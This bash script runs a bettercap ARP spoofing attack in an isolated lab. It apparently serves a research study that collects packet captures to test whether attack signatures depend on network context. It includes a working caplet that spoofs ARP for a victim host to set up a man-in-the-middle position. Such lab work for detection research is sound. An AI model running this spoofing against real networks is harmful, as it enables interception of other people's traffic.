#!/bin/bash
# S11 — bettercap ARP spoofing in an ISOLATED context (controlled context pair with S3)
# Run on VM-Attacker (Kali Linux)
#
# PURPOSE (paper Framing A, same-tool cross-context axis):
#   S3  = bettercap in a BUSY network (victim + VM-Guest + VM-Host2 active).
#   S11 = the SAME bettercap config, but ONLY attacker + victim active (isolated).
#   The ONLY difference vs S3 is network context. This makes the "behavioral
#   signature depends on context, not just tool" finding hold for a 2nd tool
#   (bettercap, a relay-family tool) in addition to arpspoof (S5/S6 vs S9).
#
# CONTROLLED-COMPARISON PROTOCOL — do NOT change the attack, only the context:
#   * Use this caplet verbatim (identical to vm_attacker_s3_bettercap.sh).
#   * Do NOT run vm_victim_normal_traffic.sh / vm_host2_traffic.sh / vm_guest_lifecycle.sh.
#   * Keep VM-Guest, VM-Guest2, VM-Host2 powered off or quiescent.
#   * Only VM-Victim (capture host) and VM-Attacker should be active.
#   * Same duration as S3 (~600s) so window counts are comparable.
#
# Usage: bash vm_attacker_s11_bettercap_isolated.sh [duration_seconds]
# Capture on VM-Victim: bash scripts/capture/tshark_capture.sh s11_bettercap_isolated 600

IFACE="eth0"
VICTIM="192.168.3.100"
DURATION="${1:-600}"

if ! command -v bettercap &>/dev/null; then
    echo "bettercap not found. Install with:"
    echo "  sudo apt update && sudo apt install -y bettercap"
    exit 1
fi

echo "S11 — bettercap ARP spoofing (ISOLATED context)"
echo "  Target  : $VICTIM"
echo "  Duration: ${DURATION}s"
echo "  NOTE    : ensure ONLY attacker + victim are active (no other host traffic)."
echo ""

# Caplet — identical to S3 so the only varied factor is network context
CAPLET_FILE="/tmp/s11_arp.cap"
cat > "$CAPLET_FILE" <<EOF
net.probe on
sleep 5
set arp.spoof.targets $VICTIM
set arp.spoof.internal true
arp.spoof on
sleep $DURATION
arp.spoof off
net.probe off
exit
EOF

sudo bettercap -iface "$IFACE" -caplet "$CAPLET_FILE"

echo "S11 done. Transfer s11_bettercap_isolated.pcap to data/full_study/ then re-run extraction."
